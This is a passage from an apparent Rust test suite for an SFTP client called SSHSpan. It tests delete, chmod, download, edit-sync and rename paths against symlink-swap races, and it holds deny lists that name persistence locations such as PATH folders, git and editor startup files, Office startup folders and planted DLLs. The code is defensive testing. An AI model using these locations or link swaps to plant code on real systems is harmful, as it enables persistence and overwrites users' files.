                _ => format!("{first}: Permission denied (code 3) (REALPATH /t/a failed: Timeout)"),
            };
            assert_eq!(why, want, "{from:?}");
        }
    }

    /// The folder is swapped when a group is done: the next one does not begin.
    #[cfg(unix)]
    #[tokio::test]
    async fn sec_recursive_delete_stops_between_two_groups_of_files() {
        let (sftp, fx) = hundred_files().await;
        for i in 0..100 {
            fx.write(&format!("/outside/f{i}"), b"keep");
        }
        let (folder, mut gone) = (fx.path("/t/a"), 0);
        fx.knobs.lock().unwrap().on_removed = Some(Box::new(move |_| {
            gone += 1;
            if gone == DELETE_AT_ONCE {
                std::fs::rename(&folder, folder.with_extension("moved")).unwrap();
                std::os::unix::fs::symlink("../outside", &folder).unwrap();
            }
        }));

        let why = remove_remote_tree(&sftp, "/t").await.unwrap_err();

        assert!(why.contains("/t/a changed while it was"), "{why}");
        assert_eq!(files_in(&fx, "/outside"), 100);
        assert_eq!(files_in(&fx, "/t/a.moved"), 100 - DELETE_AT_ONCE);
    }

    /// Files that the server keeps do not hold up the others, and the first one is named.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_file_that_cannot_be_deleted_does_not_hold_up_its_group() {
        let (sftp, fx) = hundred_files().await;
        let kept = ["/t/a/f7", "/t/a/f8", "/t/a/f70"];
        fx.knobs.lock().unwrap().remove_refused = kept.map(String::from).into();
        let gone = std::sync::atomic::AtomicU64::new(0);
        let tell = |n| gone.store(n, Ordering::SeqCst);
        let deletion = RemoteDelete::new(&sftp, &|| false, &tell);

        let why = remove_entry(&deletion, "/t/a", true).await.unwrap_err();

        let ops = fx.ops();
        let first = ops
            .iter()
            .filter_map(|op| op.strip_prefix("remove "))
            .find(|path| kept.contains(path))
            .unwrap();
        let begins = format!("rm {first}: Permission denied");
        assert!(why.starts_with(&begins), "{why}");
        assert!(why.contains("(rmdir /t/a: "), "{why}");
        assert!(kept.iter().all(|path| fx.exists(path)));
        assert_eq!(files_in(&fx, "/t/a"), 3);
        assert_eq!(gone.into_inner(), 97);
    }

    /// Stop: what is on its way goes, and nothing after it. No error is told then.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_delete_that_is_stopped_ends_after_the_files_on_their_way() {
        let (sftp, fx) = hundred_files().await;
        fx.write("/t/b/f", b"x");
        let stop = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let (stops, mut gone) = (stop.clone(), 0);
        fx.knobs.lock().unwrap().on_removed = Some(Box::new(move |_| {
            gone += 1;
            if gone == DELETE_AT_ONCE + 1 {
                stops.store(true, Ordering::SeqCst);
            }
        }));
        let stopped = || stop.load(Ordering::SeqCst);
        let deletion = RemoteDelete::new(&sftp, &stopped, &|_| ());

        let ended = remove_entry(&deletion, "/t/a", true).await;
        assert_eq!(ended, Err(String::new()));
        assert_eq!(deletion.deleted(), 2 * DELETE_AT_ONCE as u64);
        assert_eq!(files_in(&fx, "/t/a"), 100 - 2 * DELETE_AT_ONCE);

        for (path, is_dir) in [("/t/b/f", false), ("/t/b", true), ("/t", true)] {
            let ended = remove_entry(&deletion, path, is_dir).await;
            assert_eq!(ended, Err(String::new()), "{path}");
        }
        assert!(fx.exists("/t/b/f"));
    }

    /// The kinds that a listing tells can be wrong. What it calls a file and is a folder stays,
    /// with all in it, and that is said. What it calls a folder is looked at, so a link to one
    /// is unlinked and not emptied, and so is what it does not tell.
    #[cfg(unix)]
    #[tokio::test]
    async fn a_listing_that_lies_loses_nothing() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/keep/precious", b"keep me");
        fx.write("/t/d/f", b"x");
        fx.write("/t/untold/f", b"x");
        fx.write("/t/f", b"x");
        fx.symlink("../keep", "/t/link");
        fx.symlink("../keep", "/t/other");
        let mut kinds = vec![
            ("/t/link".into(), 0o040000),
            ("/t/other".into(), 0),
            ("/t/untold".into(), 0),
            ("/t/d".into(), 0o100000),
        ];
        fx.knobs.lock().unwrap().listed_as = kinds.clone();

        let why = remove_remote_tree(&sftp, "/t").await.unwrap_err();

        assert!(why.starts_with("rm /t/d: "), "{why}");
        assert!(fx.exists("/t/d/f"));
        assert_eq!(files_in(&fx, "/t"), 1);

        kinds.pop();
        fx.knobs.lock().unwrap().listed_as = kinds;
        assert_eq!(remove_remote_tree(&sftp, "/t").await, Ok(()));
        assert_eq!(fx.read("/keep/precious"), b"keep me");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn sec_recursive_chmod_stops_at_a_folder_swapped_for_a_link() {
        for (opened, swapped) in [("/t/a", "/t/a"), ("/t/a/b", "/t/a")] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            fx.write("/t/a/b/mine", b"x");
            fx.write("/t/a/f1", b"x");
            fx.write("/outside/f1", b"keep");
            fx.write("/outside/b/f1", b"keep");
            for f in ["/outside/f1", "/outside/b/f1"] {
                set_mode(&fx, f, 0o600);
            }
            fx.knobs.lock().unwrap().swap_dir_for_link_on_opendir =
                Some((opened.into(), swapped.into(), "../outside".into()));

            let result = chmod_path(&sftp, "/t", 0o777, true, true, true).await;

            let result = result.unwrap();
            assert!(
                result["failedCount"].as_u64().unwrap() >= 1,
                "{opened}: the swap is reported: {result}"
            );
            assert_eq!(fx.mode("/outside/f1"), 0o600, "{opened}");
            assert_eq!(fx.mode("/outside/b/f1"), 0o600, "{opened}");
        }
    }

    /// The same guard for the walks (download, chmod): with READLINK
    /// answering "failure" a link was walked as a folder - a folder download
    /// fetched what it points to - and with READLINK unsupported nothing at
    /// all could be told apart. An entry counts as a folder or a file only
    /// when it resolves to itself; one that resolves elsewhere is a link.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix1_walks_tell_links_apart_when_readlink_cannot() {
        use russh_sftp::protocol::StatusCode;
        for readlink in [StatusCode::Failure, StatusCode::OpUnsupported] {
            let (sftp, fx) = untyped_tree_with_links(readlink).await;
            let mut got: Vec<(String, EntryKind)> = list_remote_dir(&sftp, "/t")
                .await
                .unwrap()
                .into_iter()
                .map(|e| (e.name, e.kind))
                .collect();
            got.sort_by(|a, b| a.0.cmp(&b.0));
            assert_eq!(
                got,
                vec![
                    ("d".to_string(), EntryKind::Dir),
                    ("f".to_string(), EntryKind::File),
                    ("flink".to_string(), EntryKind::Symlink),
                    ("link".to_string(), EntryKind::Symlink),
                ],
                "{readlink:?}"
            );
            let sftp_ref: &crate::sftp::session::SftpSession = &sftp;
            let plan = plan_download("/t", "t", |dir| async move {
                list_remote_dir(sftp_ref, &dir).await
            })
            .await
            .unwrap();
            let mut files: Vec<&str> = plan.files.iter().map(|f| f.remote.as_str()).collect();
            files.sort();
            assert_eq!(files, vec!["/t/d/g", "/t/f"], "{readlink:?}");
            let out = chmod_path(&sftp, "/t", 0o600, true, true, false)
                .await
                .unwrap();
            assert_eq!(fx.mode("/keep/precious"), 0o644, "{readlink:?}: {out}");
            assert_eq!(out["skippedLinks"], 2, "{readlink:?}: {out}");
        }
    }

    // ─── A save that keeps failing is reported once ──────────────────────────

    /// A save whose swap the server refuses (a sticky shared folder,
    /// a Windows file held open, an immutable file) was tried again by every
    /// periodic check - another `ok:false` event and another full copy left
    /// as a temporary file each time - for as long as the edit stayed open.
    /// The failure is reported once and a check finds nothing new to try; the
    /// next real save tries again, after removing the temporary file the
    /// failed swap left.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix2_a_failing_save_is_not_retried_by_the_periodic_check() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        fx.knobs
            .lock()
            .unwrap()
            .remove_refused
            .push("/srv/app.conf".to_string());
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        let seen = || events.lock().unwrap().clone();

        std::fs::write(&staged, b"my edit").unwrap();
        sync.clone().react(WatchVerdict::Save).await;
        for _ in 0..3 {
            sync.clone().react(WatchVerdict::Rescan).await;
        }
        assert_eq!(seen().len(), 1, "{:?}", seen());
        assert_eq!(seen()[0]["ok"], false, "{:?}", seen());
        assert_eq!(
            temps_in(&fx, "/srv").len(),
            1,
            "{:?}",
            temps_in(&fx, "/srv")
        );

        // A real save tries again - and leaves at most one temporary file.
        sync.clone().react(WatchVerdict::Save).await;
        assert_eq!(seen().len(), 2, "{:?}", seen());
        assert_eq!(
            temps_in(&fx, "/srv").len(),
            1,
            "{:?}",
            temps_in(&fx, "/srv")
        );

        // Once the server allows it, the next save goes in; nothing is left.
        fx.knobs.lock().unwrap().remove_refused.clear();
        sync.clone().react(WatchVerdict::Save).await;
        assert_eq!(fx.read("/srv/app.conf"), b"my edit");
        assert!(
            temps_in(&fx, "/srv").is_empty(),
            "{:?}",
            temps_in(&fx, "/srv")
        );
        assert_eq!(seen().last().unwrap()["ok"], true, "{:?}", seen());
    }

    /// With the staged copy gone, every check reported the same read
    /// error again (five events in 1.3 s at a short period). Once is enough.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix2_an_unreadable_staged_copy_is_reported_once() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        std::fs::remove_file(&staged).unwrap();

        for _ in 0..3 {
            sync.clone().react(WatchVerdict::Rescan).await;
        }

        let events = events.lock().unwrap();
        assert_eq!(events.len(), 1, "{events:?}");
        let error = events[0]["error"].as_str().unwrap_or_default();
        assert!(error.contains("could not read the saved file"), "{error}");
    }

    // ─── Edit saves, local renames and write-protected program folders ───────

    /// On a server that leaves the type bits out and refuses the folder
    /// probe on a file, a temp this app wrote is accepted on its size - so the
    /// size check is what keeps a short write or someone else's file out, and
    /// the link checks (READLINK, else REALPATH identity) what keep a link
    /// out. Removing the size check fails here.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6b_an_untyped_temp_counts_as_written_only_at_its_size_and_never_as_a_link() {
        use russh_sftp::protocol::StatusCode;
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        {
            let mut knobs = fx.knobs.lock().unwrap();
            knobs.untyped_modes = true;
            knobs.opendir_file_status = Some(StatusCode::PermissionDenied);
        }
        fx.write("/d/t.tmp", b"12345");
        // Exactly the bytes written: accepted.
        regular_file_attrs(&sftp, "/d/t.tmp", Some(5))
            .await
            .expect("the written temp");
        // Another size (a short write, or not this app's file): refused.
        let err = regular_file_attrs(&sftp, "/d/t.tmp", Some(4))
            .await
            .unwrap_err();
        assert!(err.contains("not known to be a regular file"), "{err}");
        // Nothing written by this app: never accepted on its size.
        assert!(regular_file_attrs(&sftp, "/d/t.tmp", None).await.is_err());
        // A link - even to a file of exactly that size: refused.
        fx.write("/d/victim", b"12345");
        fx.symlink("victim", "/d/link.tmp");
        let err = regular_file_attrs(&sftp, "/d/link.tmp", Some(5))
            .await
            .unwrap_err();
        assert!(err.contains("symbolic link"), "{err}");
        // READLINK fails for everything: REALPATH identity decides. The temp
        // resolves to itself and is accepted at its size only; the link
        // resolves elsewhere and is still refused.
        fx.knobs.lock().unwrap().readlink_status = Some(StatusCode::Failure);
        regular_file_attrs(&sftp, "/d/t.tmp", Some(5))
            .await
            .expect("it resolves to itself");
        assert!(regular_file_attrs(&sftp, "/d/t.tmp", Some(6))
            .await
            .is_err());
        let err = regular_file_attrs(&sftp, "/d/link.tmp", Some(5))
            .await
            .unwrap_err();
        assert!(err.contains("symbolic link"), "{err}");
    }

    /// A save the watcher missed is tried by the periodic check. When
    /// that attempt failed, no later check tried it again - even once the
    /// cause was gone - until the next real save. It is retried quietly now,
    /// after a growing wait: nothing before it is due, a retry that fails
    /// again adds no event (and leaves one temporary file at most), and the
    /// outcome that changes - here, it goes in - is reported.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6b_a_failed_sync_the_watcher_missed_is_retried_quietly_after_a_wait() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        fx.knobs
            .lock()
            .unwrap()
            .remove_refused
            .push("/srv/app.conf".to_string());
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        {
            let mut quiet = sync.retry.quiet.lock().unwrap();
            quiet.first = std::time::Duration::from_millis(300);
            quiet.max = std::time::Duration::from_millis(600);
        }
        let seen = || events.lock().unwrap().clone();
        let attempts = || fx.ops().iter().filter(|op| op.starts_with("open ")).count();

        // The watcher missed the save: the periodic check finds it and tries.
        std::fs::write(&staged, b"my edit").unwrap();
        sync.clone().react(WatchVerdict::Rescan).await;
        assert_eq!(seen().len(), 1, "{:?}", seen());
        assert_eq!(seen()[0]["ok"], false, "{:?}", seen());
        let tried = attempts();
        // Not due yet: not tried again.
        sync.clone().react(WatchVerdict::Rescan).await;
        assert_eq!(attempts(), tried, "{:?}", fx.ops());
        // Due, and still failing: tried quietly.
        tokio::time::sleep(std::time::Duration::from_millis(350)).await;
        sync.clone().react(WatchVerdict::Rescan).await;
        assert!(attempts() > tried, "retried once due: {:?}", fx.ops());
        assert_eq!(seen().len(), 1, "no second event: {:?}", seen());
        assert!(
            temps_in(&fx, "/srv").len() <= 1,
            "{:?}",
            temps_in(&fx, "/srv")
        );
        // The cause is gone: the next due retry goes in, and says so.
        fx.knobs.lock().unwrap().remove_refused.clear();
        tokio::time::sleep(std::time::Duration::from_millis(650)).await;
        sync.clone().react(WatchVerdict::Rescan).await;
        assert_eq!(fx.read("/srv/app.conf"), b"my edit", "{:?}", seen());
        assert_eq!(seen().len(), 2, "{:?}", seen());
        assert_eq!(seen()[1]["ok"], true, "{:?}", seen());
        assert!(
            temps_in(&fx, "/srv").is_empty(),
            "{:?}",
            temps_in(&fx, "/srv")
        );
    }

    /// Off the main thread, two local renames to one name
    /// both passed "the destination is free" before either renamed - and the
    /// second silently replaced what the first had moved there.
    #[cfg(unix)]
    #[test]
    fn ru6b_two_local_renames_to_one_name_never_replace_each_other() {
        let local = LocalDir::new();
        let base = canonical(&local);
        let sensitive = std::sync::Arc::new(sensitive_fixture(&base));
        for (name, content) in [("a.txt", "from a"), ("b.txt", "from b")] {
            std::fs::write(base.join(name), content).unwrap();
        }
        let target = base.join("taken.txt").display().to_string();
        // Each rename, once past its check, waits (half a second at most)
        // for the other to get past its own.
        let checked =
            std::sync::Arc::new((std::sync::Mutex::new(0usize), std::sync::Condvar::new()));
        let renames: Vec<_> = ["a.txt", "b.txt"]
            .into_iter()
            .map(|name| {
                let from = base.join(name).display().to_string();
                let (to, sensitive, checked) = (target.clone(), sensitive.clone(), checked.clone());
                std::thread::spawn(move || {
                    local_rename_with(&from, &to, false, &sensitive, &|| {
                        let (count, both) = &*checked;
                        let mut past = count.lock().unwrap();
                        *past += 1;
                        both.notify_all();
                        let _ = both
                            .wait_timeout_while(past, std::time::Duration::from_millis(500), |n| {
                                *n < 2
                            })
                            .unwrap();
                    })
                })
            })
            .collect();
        let results: Vec<CmdResult<serde_json::Value>> =
            renames.into_iter().map(|r| r.join().unwrap()).collect();
        assert_eq!(
            results.iter().filter(|r| r.is_ok()).count(),
            1,
            "{results:?}"
        );
        let refused = results.iter().find_map(|r| r.as_ref().err()).unwrap();
        assert_eq!(refused.0, "taken.txt already exists.");
        let moved = std::fs::read_to_string(base.join("taken.txt")).unwrap();
        let left = if moved == "from a" { "b.txt" } else { "a.txt" };
        assert!(base.join(left).exists(), "the refused rename moved nothing");
    }

    /// On a server that reports neither size nor time, the re-check
    /// before an Overwrite compared size and time only - always empty - so it
    /// overwrote a second remote change (Bob's v3). The conflict was found by
    /// content, so it is checked by content again.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix2_overwrite_rechecks_by_content_when_the_server_has_no_stamps() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", b"v1");
        fx.knobs.lock().unwrap().strip_size_mtime = true;
        let local = LocalDir::new();
        let staged = local.0.join("staged.conf");
        std::fs::write(&staged, b"v1").unwrap();
        let (sync, events) =
            edit_sync_with(sftp, &staged, "/srv/app.conf", None, Some(b"v1")).await;
        fx.write("/srv/app.conf", b"v2 - Bob");
        std::fs::write(&staged, b"my edit").unwrap();
        sync.clone().on_change().await;
        let first = conflict_id(&events);

        fx.write("/srv/app.conf", b"v3 - Bob saved again");
        let result = sync
            .clone()
            .resolve(&first, EditResolution::Overwrite)
            .await
            .expect("a fresh conflict, not an error");

        assert_eq!(fx.read("/srv/app.conf"), b"v3 - Bob saved again");
        assert_eq!(result["conflict"], true, "{result}");
        let fresh = result["conflictId"].as_str().unwrap().to_string();
        assert_ne!(fresh, first);
        // An Overwrite of the conflict as reported goes ahead.
        sync.clone()
            .resolve(&fresh, EditResolution::Overwrite)
            .await
            .expect("overwrite");
        assert_eq!(fx.read("/srv/app.conf"), b"my edit");
    }

    /// On a server that leaves the type bits out and answers "list
    /// this folder" on a file with "permission denied", the temporary file
    /// could not be proven to be a file, so every save failed (an earlier
    /// version saved them). A temp that is not a link and holds exactly the bytes
    /// just written is accepted - with READLINK working or not.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix2_edit_saves_work_when_the_folder_probe_on_a_file_is_refused() {
        use russh_sftp::protocol::StatusCode;
        for readlink in [None, Some(StatusCode::OpUnsupported)] {
            let (sftp, fx) = crate::sftp::testkit::serve().await;
            fx.write("/srv/app.conf", b"v1");
            {
                let mut knobs = fx.knobs.lock().unwrap();
                knobs.untyped_modes = true;
                knobs.opendir_file_status = Some(StatusCode::PermissionDenied);
                knobs.readlink_status = readlink;
            }
            let local = LocalDir::new();
            let staged = local.0.join("staged.conf");
            std::fs::write(&staged, b"my edit").unwrap();

            let up = upload_edited_file(&sftp, &staged, "/srv/app.conf", None).await;

            assert!(up.is_ok(), "{readlink:?}: {up:?}");
            assert_eq!(fx.read("/srv/app.conf"), b"my edit", "{readlink:?}");
            assert!(temps_in(&fx, "/srv").is_empty(), "{readlink:?}");
        }
    }

    /// Two `sftp_open_for_edit` calls for the same file at the same
    /// time both downloaded it, then the second ended the first - whose
    /// caller had already handed its copy to an editor (deleted, its saves
    /// never synced, no event). One session survives and both callers get it.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_fix2_two_concurrent_opens_of_one_file_share_one_session() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/app.conf", &vec![b'x'; 200_000]);
        let registry = EditRegistry::new();
        let temp = LocalDir::new();
        let sftp = Arc::new(sftp);
        let emit: Arc<dyn Fn(serde_json::Value) + Send + Sync> = Arc::new(|_| {});
        let open = || {
            open_for_edit_in(
                &registry,
                sftp.clone(),
                "sess".to_string(),
                "/srv/app.conf".to_string(),
                temp.0.clone(),
                emit.clone(),
            )
        };

        let (a, b) = tokio::join!(open(), open());
        let (a, b) = (a.expect("first open"), b.expect("second open"));

        assert_eq!(a["editId"], b["editId"], "{a} {b}");
        assert_eq!(a["localPath"], b["localPath"], "{a} {b}");
        let live = registry
            .live_for_key("sess:/srv/app.conf")
            .expect("one live session");
        assert!(!live.is_stopped());
        assert_eq!(a["editId"], live.edit_id());
        let local = a["localPath"].as_str().unwrap();
        assert!(std::path::Path::new(local).exists());
        let staged: Vec<PathBuf> = std::fs::read_dir(&temp.0)
            .unwrap()
            .flatten()
            .map(|e| e.path())
            .collect();
        assert_eq!(staged.len(), 1, "the second copy is deleted: {staged:?}");
        registry.stop_all();
    }

    /// Places where a written file runs when a program is
    /// next used: user folders on the PATH, git's settings, the PAM
    /// environment and the editors' startup files (SSHSpan's edit flow starts
    /// the system editor). Writing there is refused; reading stays allowed.
    #[test]
    fn ru6a_fix2_program_and_path_locations_are_refused_for_writes() {
        let Some(home) = dirs::home_dir() else { return };
        let at = |rel: &str| {
            rel.split('/')
                .fold(home.clone(), |p, part| p.join(part))
                .display()
                .to_string()
        };
        for rel in [
            ".local/bin/ls",
            "bin/ls",
            ".gitconfig",
            ".config/git/config",
            ".pam_environment",
            ".vimrc",
            ".vim/plugin/evil.vim",
            ".config/nvim/init.lua",
            ".emacs",
            ".emacs.d/init.el",
            ".config/emacs/init.el",
        ] {
            assert!(
                validate_sftp_local_path(&at(rel), LocalAccess::Write).is_err(),
                "{rel} must not be writable"
            );
        }
        for rel in [
            ".gitconfig",
            ".vimrc",
            ".emacs.d/init.el",
            ".local/bin/tool",
        ] {
            assert!(
                validate_sftp_local_path(&at(rel), LocalAccess::Read).is_ok(),
                "{rel} may be uploaded"
            );
        }
        for rel in [".gitconfig.bak", ".local/binaries/x", "notes.txt"] {
            assert!(
                validate_sftp_local_path(&at(rel), LocalAccess::Write).is_ok(),
                "{rel} stays writable"
            );
        }
    }

    /// The layout: every PATH folder inside the home folder counts
    /// (not the home folder itself, nor folders elsewhere), and on Windows
    /// the WindowsApps folder, Office's startup folders and template, and
    /// Windows Terminal's settings in each of its package folders. (Unix
    /// spellings: `/h` is not an absolute path on Windows.)
    #[cfg(unix)]
    #[test]
    fn ru6a_fix2_program_locations_follow_the_path_office_and_terminal() {
        use std::path::Path;
        let home = Path::new("/h");
        let found = home_program_locations(
            home,
            &[home.join(".config"), PathBuf::from("/x/cfg")],
            &[
                home.join(".cargo").join("bin"),
                home.to_path_buf(),
                PathBuf::from("/usr/bin"),
                PathBuf::from("relative/bin"),
            ],
        );
        for p in [
            "/h/.local/bin",
            "/h/bin",
            "/h/.cargo/bin",
            "/h/.gitconfig",
            "/h/.vim",
            "/h/.emacs.d",
            "/h/.config/git",
            "/x/cfg/nvim",
        ] {
            assert!(found.contains(&PathBuf::from(p)), "{p}: {found:?}");
        }
        for p in ["/h", "/usr/bin", "relative/bin"] {
            assert!(!found.contains(&PathBuf::from(p)), "{p}: {found:?}");
        }

        let windows = windows_program_locations(
            Some(Path::new("/r/Roaming")),
            Some(Path::new("/r/Local")),
            &[PathBuf::from(
                "/r/Local/Packages/Microsoft.WindowsTerminal_8wekyb3d8bbwe",
            )],
        );
        for p in [
            "/r/Roaming/Microsoft/Word/STARTUP",
            "/r/Roaming/Microsoft/Excel/XLSTART",
            "/r/Roaming/Microsoft/Templates/Normal.dotm",
            "/r/Local/Microsoft/WindowsApps",
            "/r/Local/Microsoft/Windows Terminal/settings.json",
            "/r/Local/Packages/Microsoft.WindowsTerminal_8wekyb3d8bbwe/LocalState/settings.json",
        ] {
            assert!(windows.contains(&PathBuf::from(p)), "{p}: {windows:?}");
        }
        assert!(windows_program_locations(None, None, &[]).is_empty());
    }

    /// Windows Terminal's package folders are found by name (stable,
    /// preview, canary), and nothing else in the folder is taken for one.
    #[cfg(unix)]
    #[test]
    fn ru6a_fix2_windows_terminal_packages_are_found_by_name() {
        let local = LocalDir::new();
        for name in [
            "Microsoft.WindowsTerminal_8wekyb3d8bbwe",
            "Microsoft.WindowsTerminalPreview_8wekyb3d8bbwe",
            "Microsoft.WindowsCalculator_8wekyb3d8bbwe",
        ] {
            std::fs::create_dir_all(local.0.join(name)).unwrap();
        }
        let mut found: Vec<String> = windows_terminal_packages(&local.0)
            .iter()
            .map(|p| p.file_name().unwrap().to_string_lossy().into_owned())
            .collect();
        found.sort();
        assert_eq!(
            found,
            vec![
                "Microsoft.WindowsTerminalPreview_8wekyb3d8bbwe",
                "Microsoft.WindowsTerminal_8wekyb3d8bbwe",
            ]
        );
        assert!(windows_terminal_packages(&local.0.join("missing")).is_empty());
    }

    // ── SSHSpan's own program and data folders ──────────────────────────────

    /// A DLL planted beside the executable, a replaced AppImage or a file
    /// written into the webview's profile runs (or loads) at SSHSpan's next
    /// start: writing and deleting there is refused; reading stays allowed.
    #[test]
    fn rw_s3_the_install_folder_appimage_and_webview_profile_are_refused_for_writes() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        let profile = base
            .join("local")
            .join(BUNDLE_IDENTIFIER)
            .join("EBWebView/Default/Preferences");
        for p in [
            base.join("opt/SSHSpan/version.dll"),
            base.join("opt/SSHSpan/sshspan"),
            base.join("home/Apps/SSHSpan.AppImage"),
            profile.clone(),
        ] {
            assert!(
                s.refusal(&p, LocalAccess::Write).is_some(),
                "{} must not be writable",
                p.display()
            );
            assert!(
                s.refusal(&p, LocalAccess::Read).is_none(),
                "{} may be read",
                p.display()
            );
        }
        // Deleting or moving a folder that holds one of them is refused too.
        for p in [base.join("opt"), base.join("home/Apps"), base.join("local")] {
            assert!(
                s.held_by(&p).is_some(),
                "{} holds SSHSpan's files",
                p.display()
            );
        }
        // Neighbours stay writable.
        for p in [
            base.join("opt/Other/tool.dll"),
            base.join("home/Apps/Other.AppImage"),
            base.join("local/org.sshspan.app.bak/x"),
        ] {
            assert!(
                s.refusal(&p, LocalAccess::Write).is_none(),
                "{} stays writable",
                p.display()
            );
        }
    }

    /// The same through the real rules on this machine: beside the running
    /// executable (the test binary here) and in the webview's per-user
    /// folders.
    #[test]
    fn rw_s3_the_real_program_and_webview_folders_are_refused_for_writes() {
        let exe = std::env::current_exe().unwrap();
        let beside = exe.parent().unwrap().join("planted.dll");
        assert!(
            validate_sftp_local_path(&beside.display().to_string(), LocalAccess::Write).is_err(),
            "{} must not be writable",
            beside.display()
        );
        assert!(
            validate_sftp_local_path(&exe.display().to_string(), LocalAccess::Read).is_ok(),
            "the executable may be read"
        );
        for base in [dirs::data_local_dir(), dirs::cache_dir()]
            .into_iter()
            .flatten()
        {
            let p = base
                .join(BUNDLE_IDENTIFIER)
                .join("EBWebView")
                .join("Local State");
            assert!(
                validate_sftp_local_path(&p.display().to_string(), LocalAccess::Write).is_err(),
                "{} must not be writable",
                p.display()
            );
        }
    }

    /// The layout: the folder the executable runs from, or on macOS its
    /// `.app` bundle; only the executable when it runs straight from the home
    /// folder, above it or from a drive root; the AppImage file; relative
    /// spellings ignored. (Unix spellings.)
    #[cfg(unix)]
    #[test]
    fn rw_s3_the_program_locations_follow_the_executable() {
        use std::path::Path;
        let home = Some(Path::new("/home/u"));
        let at = |exe: &str, appimage: Option<&str>| {
            app_program_locations(
                Some(Path::new(exe)),
                appimage.map(Path::new),
                home,
                &[],
                false,
            )
            .files
        };
        assert_eq!(
            at("/opt/SSHSpan/sshspan", None),
            vec![PathBuf::from("/opt/SSHSpan")]
        );
        assert_eq!(
            at("/Applications/SSHSpan.app/Contents/MacOS/sshspan", None),
            vec![PathBuf::from("/Applications/SSHSpan.app")]
        );
        assert_eq!(
            at("/home/u/sshspan", None),
            vec![PathBuf::from("/home/u/sshspan")],
            "not the whole home folder"
        );
        assert_eq!(at("/sshspan", None), vec![PathBuf::from("/sshspan")]);
        assert_eq!(
            at(
                "/tmp/.mount_SSHSpaX/usr/bin/sshspan",
                Some("/home/u/Apps/SSHSpan.AppImage")
            ),
            vec![
                PathBuf::from("/tmp/.mount_SSHSpaX/usr/bin"),
                PathBuf::from("/home/u/Apps/SSHSpan.AppImage")
            ]
        );
        assert_eq!(
            at("/opt/SSHSpan/sshspan", Some("relative.AppImage")),
            vec![PathBuf::from("/opt/SSHSpan")]
        );
        assert!(app_program_locations(None, None, home, &[], false)
            .files
            .is_empty());
        let data = app_data_locations(
            &[PathBuf::from("/home/u/.cache/sshspan")],
            &[
                PathBuf::from("/home/u/.local/share"),
                PathBuf::from("/home/u/.cache"),
            ],
            home,
        );
        for p in [
            "/home/u/.cache/sshspan",
            "/home/u/.local/share/org.sshspan.app",
            "/home/u/.cache/org.sshspan.app",
            "/home/u/Library/WebKit/org.sshspan.app",
        ] {
            assert!(data.contains(&PathBuf::from(p)), "{p}: {data:?}");
        }
    }

    /// The identifier the webview's folders are named after is the one the
    /// app is built with.
    #[test]
    fn rw_s3_the_bundle_identifier_is_the_one_in_tauri_conf() {
        let conf: serde_json::Value =
            serde_json::from_str(include_str!("../../tauri.conf.json")).unwrap();
        assert_eq!(conf["identifier"], BUNDLE_IDENTIFIER);
    }

    /// A copy run straight from Downloads, the Desktop or Documents protects
    /// only the executable - and, on Windows, the DLLs beside it, which it
    /// loads at its next start - not the whole folder, which refused every
    /// ordinary download there. Its own folder below one of them (an
    /// extracted portable copy) is protected whole. (Unix spellings.)
    #[cfg(unix)]
    #[test]
    fn rw_fix1_an_executable_in_a_personal_folder_protects_only_itself() {
        use std::path::Path;
        let home = Path::new("/home/u");
        let personal = [
            home.join("Downloads"),
            home.join("Desktop"),
            home.join("Documents"),
        ];
        for dir in &personal {
            let exe = dir.join("sshspan");
            let program = app_program_locations(Some(&exe), None, Some(home), &personal, false);
            assert_eq!(program.files, vec![exe.clone()], "{}", dir.display());
            assert!(program.dll_dirs.is_empty());
            let windows = app_program_locations(Some(&exe), None, Some(home), &personal, true);
            assert_eq!(windows.files, vec![exe.clone()], "{}", dir.display());
            assert_eq!(windows.dll_dirs, vec![dir.clone()]);
        }
        let own = home.join("Downloads/SSHSpan/sshspan");
        let program = app_program_locations(Some(&own), None, Some(home), &personal, true);
        assert_eq!(program.files, vec![home.join("Downloads/SSHSpan")]);
        assert!(program.dll_dirs.is_empty());
        let in_home = home.join("sshspan");
        let program = app_program_locations(Some(&in_home), None, Some(home), &personal, true);
        assert_eq!(program.files, vec![in_home]);
        assert_eq!(program.dll_dirs, vec![home.to_path_buf()]);
    }

    /// The same with Windows paths: a portable copy in Downloads, Desktop or
    /// Documents, and an installed one under Program Files.
    #[cfg(windows)]
    #[test]
    fn rw_fix1_windows_personal_folders_protect_only_the_executable_and_its_dlls() {
        use std::path::{Path, PathBuf};
        let home = Path::new(r"C:\Users\u");
        let personal = [
            PathBuf::from(r"C:\Users\u\Downloads"),
